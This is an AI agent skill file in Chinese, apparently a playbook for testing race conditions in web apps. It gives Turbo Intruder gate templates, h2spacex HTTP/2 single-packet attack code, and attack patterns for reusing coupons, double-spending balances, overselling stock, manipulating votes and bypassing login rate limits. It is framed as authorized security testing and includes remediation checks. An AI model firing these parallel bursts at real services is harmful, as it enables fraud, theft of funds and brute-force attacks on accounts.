---
name: race-condition
description: >-
  面向 Web 应用的竞态条件与 TOCTOU 测试。适用于测试一次性操作、并发 HTTP 滥用、速率限制绕过、
  Turbo Intruder gate、HTTP/2 单包攻击以及 CWE-362 风格的同步缺口。
---

# SKILL: 竞态条件 —— 测试与利用手册

> **AI LOAD INSTRUCTION**：将竞态条件视为**授权/状态完整性**问题：非原子的先读后写会让多个请求观察到过期状态。优先关注**一次性**或**类似余额**的操作。将**并行传输**（HTTP/1.1 last-byte 同步、HTTP/2 单包、Turbo Intruder gate）与**应用层证据**（重复的成功响应、不一致的余额、重复的账目行）结合起来。**仅限授权测试。** 路由提示：对于业务流程、优惠券、库存或一次性奖励，从此技能开始，并交叉加载 `business-logic-vulnerabilities`。

---

## 0. 快速开始 —— 优先测试什么

目标是那些**检查**与**更新**不太可能是单个原子数据库操作的端点：

| 优先级 | 操作类别 | 示例路径 / 参数 |
|----------|------------------|----------------------------|
| 1 | 一次性兑换 / 优惠券 / 奖励 | `redeem`, `apply_coupon`, `claim_reward`, `voucher` |
| 2 | 余额 / 配额 / 库存扣减 | `transfer`, `purchase`, `reserve`, `inventory` |
| 3 | 邀请 / 推荐 / 注册奖励 | `invite_accept`, `referral_claim` |
| 4 | 密码 / 邮箱 / MFA 验证 | `verify_token`, `confirm_email`, `reset_password` |
| 5 | 看似幂等但缺少强键的 API | 每个用户只应成功一次的 `POST` |

**第一步（概念层面）**：

1. 在代理中捕获**改变状态**的请求。
2. 在工具允许的范围内**尽可能同时**地发送 **20–100** 份副本。
3. 对结果分类：**预期 0/1 次成功** 与 **N 次成功** 或 **最终状态不一致**。

---

## 1. 核心概念

### 1.1 TOCTOU（Time-of-check to time-of-use）

```
Thread A                    Thread B
   |                            |
   +-- CHECK (resource OK)      |
   |                            +-- CHECK (resource OK)  ← both see "OK"
   +-- USE / UPDATE             |
   |                            +-- USE / UPDATE           ← duplicate effect
```

**TOCTOU** 意味着**决策**（检查）与**变更**（使用）不是不可分割的一步。

### 1.2 非原子的先读后写

典型的易受攻击伪流程：

```text
balance = SELECT balance FROM accounts WHERE id = ?
if balance >= amount:
    UPDATE accounts SET balance = balance - ? WHERE id = ?
```

两个并发请求都可能在 `if` 判断处通过，而此时尚没有任何 `UPDATE` 提交。

### 1.3 数据库层与应用层的锁缺口

| 层级 | 出错方式 |
|-------|------------------|
| **应用层** | 内存标志、缓存或会话显示“尚未使用”，而数据库已更新 —— 或相反。 |
| **ORM / 服务层** | 存在两个实例且没有分布式锁；双方都认为决策权归自己所有。 |
| **数据库** | 缺少 `SELECT … FOR UPDATE`、隔离级别错误，或逻辑分散在多条语句中而没有事务。 |
| **API 网关** | 按 IP 的限流采用**先检查后自增** —— 并行突发请求会通过重复检查。 |

**提示**：`UNIQUE` 约束和**幂等键**往往能消除整类缺陷 —— 测试应用是否在热路径上**强制执行**它们。

---

## 2. 攻击模式

### 2.1 Limit-overrun（重复兑换 / 重复领取）

并行多次发送**同一个**已认证请求：

```http
POST /api/v1/rewards/claim HTTP/1.1
Host: target.example
Authorization: Bearer <token>
Content-Type: application/json

{"reward_id":"welcome_bonus"}
```

**成功信号**：HTTP `200`/`201` 出现多次、账目重复，或余额高于策略允许的上限。

### 2.2 通过同时性绕过速率限制

如果限流实现为**每请求检查计数器**且没有原子自增：

```http
POST /api/v1/login HTTP/1.1
Host: target.example
Content-Type: application/json

{"email":"victim@example.com","password":"wrong"}
```

在一波中并发发出 **N** 次尝试；与 **N** 次顺序尝试进行对比。

**成功信号**：接受的失败次数超过文档所述上限，或当突发请求在单个窗口内完成时锁定从未触发。

### 2.3 多步骤利用（抢在流水线之前）

工作流：`create → pay → confirm`。如果 **confirm** 没有与 **pay** 的完成在密码学上绑定：

1. 从同一会话/同一物品启动两条并行流水线。
2. 在通道 A 的 **pay** 仍在进行中或已被放弃时，于通道 B 完成 **confirm**。

**成功信号**：物品在无匹配付款的情况下被标记为已付款/已发货，或状态向后跳跃。

---

## 3. HTTP/1.1 LAST-BYTE 同步

**思路**：让所有请求**阻塞**，直到每个 socket 都已发送完整请求的**除最后一个字节**之外的全部内容；然后一齐释放最后一个字节，使服务器在极短的时间窗口内收到它们。

```text
Client 1: [headers + body - 1 byte] ----hold----+
Client 2: [headers + body - 1 byte] ----hold----+--> flush last byte together
Client N: [headers + body - 1 byte] ----hold----+
```

**原因**：相比在 Repeater 中朴素地顺序粘贴，这能减少各副本之间的**网络抖动**。

**工具**：自定义脚本、某些 Burp 扩展，或作为同步释放的实用替代方案的 **Turbo Intruder** `gate` 模式（见 §5）。

---

## 4. HTTP/2 单包攻击

**思路**：复用多条完整的 HTTP/2 流并**合并**它们的帧，使所有请求的首字节都在**一个** TCP 段中离开网卡（或彼此间隔极小）。接收端的调度随后以**亚毫秒级**的间隔处理它们。

**Burp Repeater（现代工作流）**：

1. 打开多个标签页或选中多个请求。
2. 在可用时使用 **Send group (parallel)** / **single-packet attack**。
3. 如果目标支持，优先使用 HTTP/2。

```text
  [ Req A stream ]
  [ Req B stream ]  --HTTP/2-->  one burst -->  app worker pool
  [ Req C stream ]
```

**为什么它往往优于 HTTP/1.1 last-byte 技巧**：线上对齐更紧密；对每连接串行化的依赖更少。

---

## 5. TURBO INTRUDER 模板

仓库：[PortSwigger/turbo-intruder](https://github.com/PortSwigger/turbo-intruder)（Burp Suite 扩展）。

### 5.1 模板 1 —— 同一端点，gate 释放

**设置**：`concurrentConnections=30`、`requestsPerConnection=30`，使用 **gate** 让所有线程同时触发。

**核心模式**（重复 N 次，然后释放）：

```python
for _ in range(N):
    engine.queue(request, gate='race1')
engine.openGate('race1')
```

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=30,
                           requestsPerConnection=30,
                           pipeline=False,
                           engine=Engine.THREADED,
                           maxRetriesPerRequest=0
                           )

    for i in range(30):
        engine.queue(target.req, gate='race1')

    engine.openGate('race1')

def handleResponse(req, interesting):
    table.add(req)
```

**请求头要求**（每个排队的副本都唯一，便于日志关联；Turbo Intruder payload 占位符）：

```http
x-request: %s
```

与 wordlist（或其他 payload 来源）配合时，Turbo Intruder 会为每个请求替换 `%s` —— 在发送到 Turbo Intruder 之前，将此请求头保留在 Repeater 的**基础请求**中。HTTP 头名大小写不敏感；为日志 grep 使用一致的名称。

### 5.2 模板 2 —— 多端点，同一 gate

**模式**：一个发往 **target-1** 的 **POST**（状态变更）加上多个发往 **target-2** 的 **GET**（读取侧）同时释放，以扩大对 TOCTOU 窗口的观察。

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=30,
                           requestsPerConnection=30,
                           pipeline=False,
                           engine=Engine.THREADED,
                           maxRetriesPerRequest=0
                           )

    engine.queue(post_to_target1, gate='race1')
    for _ in range(30):
        engine.queue(get_target2, gate='race1')

    engine.openGate('race1')
```

如果端点不同，可通过复制 `RequestEngine` 实例来调整主机/路径（Turbo Intruder 支持多个引擎 —— 请查阅适用于你的 Burp 版本的上游文档）。

---

## 6. CVE 参考 —— CVE-2022-4037

**CVE-2022-4037**（GitLab CE/EE）：竞态条件导致**已验证邮箱地址伪造**，并在产品作为 **OAuth 身份提供方**时带来风险 —— 涉及第三方账号关联/影响场景。**CWE-362**。公开研究中使用 **HTTP/2 单包**风格的时序赢得了极窄的窗口。

**给测试人员的启示**：邮箱验证、OAuth 关联以及“确认所有权”流程都是高价值的竞态目标 —— 不只是优惠券和余额。

**参考资料（官方 / 中立）**：

- [NVD — CVE-2022-4037](https://nvd.nist.gov/vuln/detail/CVE-2022-4037)
- GitLab 安全公告及厂商 CVE JSON 中的受影响版本范围

---

## 7. 工具

| 工具 | 作用 |
|------|------|
| [PortSwigger/turbo-intruder](https://github.com/PortSwigger/turbo-intruder) | 高并发重放、**gate**、在 Burp 中编写脚本。 |
| [JavanXD/Raceocat](https://github.com/JavanXD/Raceocat) | 面向竞态的 HTTP 客户端模式（请验证与你技术栈的兼容性）。 |
| [nxenon/h2spacex](https://github.com/nxenon/h2spacex) | HTTP/2 底层 / 单包风格的实验（请负责任地使用，仅限授权目标）。 |
| **Burp Suite — Repeater** | 用于多请求同步的 **Send group (parallel)** / **single-packet attack**。 |

---

## 8. 决策树

```text
                         START: state-changing API?
                                    |
                     NO -----------+---------- YES
                      |                        |
                   stop here              one-time / balance / verify?
                                                    |
                          +-------------------------+-------------------------+
                          |                         |                         |
                    coupon-like                 rate limit                  multi-step
                          |                         |                         |
                   parallel same req          parallel vs serial         parallel pipelines
                          |                         |                         |
                   duplicate success?           limit exceeded?          state mismatch?
                     /       \                    /       \                  /       \
                   YES       NO                 YES       NO               YES       NO
                    |         |                  |         |                |         |
              report +    try HTTP/2        report +    try TI        report +   deepen
              evidence    single-packet      evidence    gates                     per-step
                    |         |                  |         |                |         |
                    +----+----+                  +----+----+                +----+----+
                         |                            |                          |
                    tool pick                    tool pick                  tool pick
                         v                            v                          v
              Burp group / h2spacex            TI gates / Raceocat          TI + trace IDs
```

**如何确认（证据清单）**：

1. 并行情况下**可复现**的重复成功，而非偶发的单次重试。
2. **服务端**留痕：两行记录、两封邮件、两次授予，或最终余额错误。
3. 在日志中与 `x-request`（或类似）标记或唯一请求体字段进行**关联**（已授权环境）。

**路由总结**：如果场景更偏向业务规则、定价或工作流绕过，请加载 `skills/business-logic-vulnerabilities/SKILL.md`；本文件侧重于**并发与传输层同步**。

---

## 9. HTTP/2 单包攻击 —— 详细机制

### 9.1 TCP Nagle 算法与帧合并

TCP 的 Nagle 算法（RFC 896）会缓冲小的写入，并将它们合并为更少、更大的段。当 HTTP/2 客户端连续快速写入多个 HEADERS+DATA 帧且**帧之间不刷新**时，内核会将它们合并为单个 TCP 段（最大到 MSS，在以太网上通常约 1460 字节）。

```text
Application layer:   [Stream 1 H+D] [Stream 3 H+D] [Stream 5 H+D]
                            ↓ TCP Nagle coalescing ↓
TCP segment:         [Stream 1 H+D | Stream 3 H+D | Stream 5 H+D]  ← one packet on the wire
```

- `TCP_NODELAY` **禁用**（默认）→ Nagle 生效 → 合并自然发生
- 如果设置了 `TCP_NODELAY`，客户端必须使用 `writev()` / gather-write 系统调用来批量发送帧
- 实际限制：每个 1460 字节 MSS 约 20–30 个小请求；超过后会跨包拆分并降低同步效果

### 9.2 服务端请求队列处理

```text
NIC IRQ → kernel recv buffer → HTTP/2 demuxer → concurrent dispatch

  ┌─ Stream 1 → worker thread A ─┐
  ├─ Stream 3 → worker thread B ─┤  sub-microsecond spacing
  └─ Stream 5 → worker thread C ─┘
```

1. 单次 `recv()` 系统调用返回整个段
2. HTTP/2 帧解析器从同一段中解复用各条流
3. 分发器扇出到应用 worker 池

在现代服务器上，首个到最后一个请求的分发间隔为 **< 100 μs** —— 比 HTTP/1.1 last-byte 同步（约 1–5 ms 网络抖动）紧密数个数量级。

### 9.3 HTTP/2 与 HTTP/1.1 Last-Byte 对比

| 因素 | HTTP/2 单包 | HTTP/1.1 Last-Byte |
|--------|---------------------|-------------------|
| 所需连接数 | 1 | N（每个请求一个） |
| 线上同步 | 同一 TCP 段 | "同时"释放的 N 个段 |
| 网络抖动影响 | 零（同一包） | 每条连接有独立的 RTT |
| 服务端分发间隔 | < 100 μs | 通常 1–5 ms |
| 实际限制 | 每个 MTU 约 20–30 个请求 | 受连接建立限制 |

### 9.4 使用 h2spacex 实际执行

```python
import h2spacex

h2_conn = h2spacex.H2OnTCPSocket(
    hostname='target.example.com',
    port_number=443
)

headers_list = []
for i in range(20):
    headers_list.append([
        (':method', 'POST'),
        (':path', '/api/v1/rewards/claim'),
        (':authority', 'target.example.com'),
        (':scheme', 'https'),
        ('content-type', 'application/json'),
        ('authorization', 'Bearer TOKEN'),
    ])

h2_conn.setup_connection()
h2_conn.send_ping_frame()
h2_conn.send_multiple_requests_at_once(
    headers_list,
    body_list=[b'{"reward_id":"welcome_bonus"}'] * 20
)
responses = h2_conn.read_multiple_responses()
```

---

## 10. 数据库隔离级别利用矩阵

| 隔离级别 | 利用的现象 | 攻击窗口 | 典型的易受攻击模式 |
|----------------|---------------------|---------------|---------------------------|
| **READ UNCOMMITTED** | 脏读 | 线程 B 读取线程 A 未提交的写入 | `SELECT balance` 看到进行中的扣减，继续按过期逻辑执行 |
| **READ COMMITTED** | 不可重复读（TOCTOU） | 两个线程读到已提交的余额，都通过检查，都执行扣减 | `SELECT` → 应用检查 → `UPDATE`（不带 `FOR UPDATE`） |
| **REPEATABLE READ** | 幻读 | 快照隔离隐藏并发插入；两个线程都看到 "0 claims" 并插入 | 缺少 UNIQUE 约束的 `INSERT IF NOT EXISTS` 模式 |
| **SERIALIZABLE** | 咨询锁（advisory lock）绕过 | 应用使用 `pg_advisory_lock()` / `GET_LOCK()` 时作用域错误或键可推导 | 锁键来自用户输入；session 与 transaction 作用域不匹配 |

### READ COMMITTED TOCTOU（生产环境最常见）

```sql
-- Thread A                            -- Thread B
SELECT balance FROM accounts           SELECT balance FROM accounts
  WHERE id=1;  -- returns 100            WHERE id=1;  -- returns 100
-- app: 100 >= 100 ✓                   -- app: 100 >= 100 ✓
UPDATE accounts SET balance =          UPDATE accounts SET balance =
  balance - 100 WHERE id=1;             balance - 100 WHERE id=1;
COMMIT; -- balance = 0                 COMMIT; -- balance = -100 ← double-spend
```

**修复验证**：`SELECT ... FOR UPDATE` 应阻塞线程 B 的 SELECT，直到线程 A 提交。

### REPEATABLE READ 幻读插入

```sql
-- Thread A (snapshot at T0)           -- Thread B (snapshot at T0)
SELECT count(*) FROM claims            SELECT count(*) FROM claims
  WHERE user_id=1 AND coupon='X';        WHERE user_id=1 AND coupon='X';
-- returns 0 (snapshot)                -- returns 0 (snapshot)
INSERT INTO claims ...;                INSERT INTO claims ...;
COMMIT; -- succeeds                    COMMIT; -- succeeds ← duplicate claim
```

**修复**：无论隔离级别如何，`UNIQUE(user_id, coupon_id)` 约束都会使其中一条 INSERT 因重复键错误而失败。

### SERIALIZABLE 咨询锁绕过

```sql
-- Application intends: one lock per coupon
SELECT pg_advisory_lock(hashtext('coupon_' || $coupon_id));
-- Bypass vectors:
--   1. Lock is session-scoped but transaction rolls back → lock persists, next txn skips
--   2. Different code path reaches claim logic without acquiring the lock
--   3. Attacker triggers claim via alternative API endpoint that lacks locking
```

### 快速审计清单

```text
□ SHOW TRANSACTION ISOLATION LEVEL — what level is the database running?
□ Does the hot path use SELECT ... FOR UPDATE or explicit row locks?
□ Is the check-then-act sequence inside a single transaction?
□ Are UNIQUE constraints enforced on the critical state table?
□ Multi-instance deployment: is there a distributed lock (Redis SETNX / Zookeeper)?
```

---

## 11. LIMIT-OVERRUN 攻击模式

### 11.1 优惠券 / 促销码复用

```text
Target:   POST /api/apply-coupon {"code":"SUMMER50"}
Expected: One use per user
Attack:   20 parallel identical requests
Evidence: Multiple 200 responses, final order total = N × discount applied
```

变体：同一优惠券用于不同购物车商品；apply-coupon 与 checkout 并行（优惠券仅在结账时消耗）。

### 11.2 投票 / 评分操纵

```text
Target:   POST /api/vote {"post_id":123,"direction":"up"}
Expected: One vote per user per post
Attack:   50 parallel vote requests
Evidence: Vote count += N, or DB shows multiple vote rows for same user+post
```

### 11.3 余额双花

```text
Target:   POST /api/transfer {"to":"attacker","amount":100}
Balance:  Exactly 100
Attack:   2+ parallel transfers
Evidence: Both succeed, sender balance goes negative, recipient receives 200
```

更高价值的变体：向外部系统提现（加密货币、银行转账），此类场景难以撤销。

### 11.4 库存超卖

```text
Target:   POST /api/purchase {"item_id":"limited_edition","qty":1}
Stock:    1 remaining
Attack:   20 parallel purchase requests
Evidence: Multiple orders created, stock counter goes negative
```

组合攻击：加入购物车与结账是分开的步骤，各自独立检查库存。

### 11.5 推荐 / 注册奖励

```text
Target:   POST /api/referral/claim {"code":"REF_ABC"}
Expected: One claim per referred user
Attack:   Parallel claims from same session
Evidence: Bonus credited to referrer multiple times
```

---

## 12. 单包多端点攻击

不再发送同一请求的 N 份副本，而是在一次 HTTP/2 单包突发中向**不同端点**发送请求。这会同时命中检查路径与使用路径，从而扩大 TOCTOU 窗口。

### 模式 1：状态检查 + 状态变更

```text
Single TCP segment:
  Stream 1: GET  /api/balance       ← probe pre-state
  Stream 3: POST /api/transfer      ← mutate
  Stream 5: POST /api/transfer      ← mutate (duplicate)
  Stream 7: GET  /api/balance       ← probe post-state
```

流 1 与流 7 之间的余额不一致即证明命中了竞态窗口。

### 模式 2：跨资源竞态

```text
Single TCP segment:
  Stream 1: POST /api/coupon/apply   ← apply discount
  Stream 3: POST /api/order/checkout ← finalize order
```

如果优惠券应用与结账各自独立检查价格，折扣可能在结账锁定价格之后才生效。

### 模式 3：认证验证 + 特权操作

```text
Single TCP segment:
  Stream 1: POST /api/email/verify?token=TOKEN  ← verify email
  Stream 3: POST /api/account/upgrade            ← requires verified email
```

升级操作可能在验证正在处理但尚未提交的短暂窗口内成功。

### 实际配置

Burp Repeater：将目标为**不同路径**的请求加入同一分组 → "Send group (single packet)"。

```python
headers_balance = [(':method','GET'), (':path','/api/balance'), ...]
headers_transfer = [(':method','POST'), (':path','/api/transfer'), ...]

all_headers = [headers_balance] + [headers_transfer]*5 + [headers_balance]
all_bodies = [b''] + [b'{"to":"attacker","amount":100}']*5 + [b'']

h2_conn.send_multiple_requests_at_once(all_headers, body_list=all_bodies)
```

---

## 相关

- **business-logic-vulnerabilities** —— 工作流、优惠券滥用以及逻辑优先的检查清单（`../business-logic-vulnerabilities/SKILL.md`）。
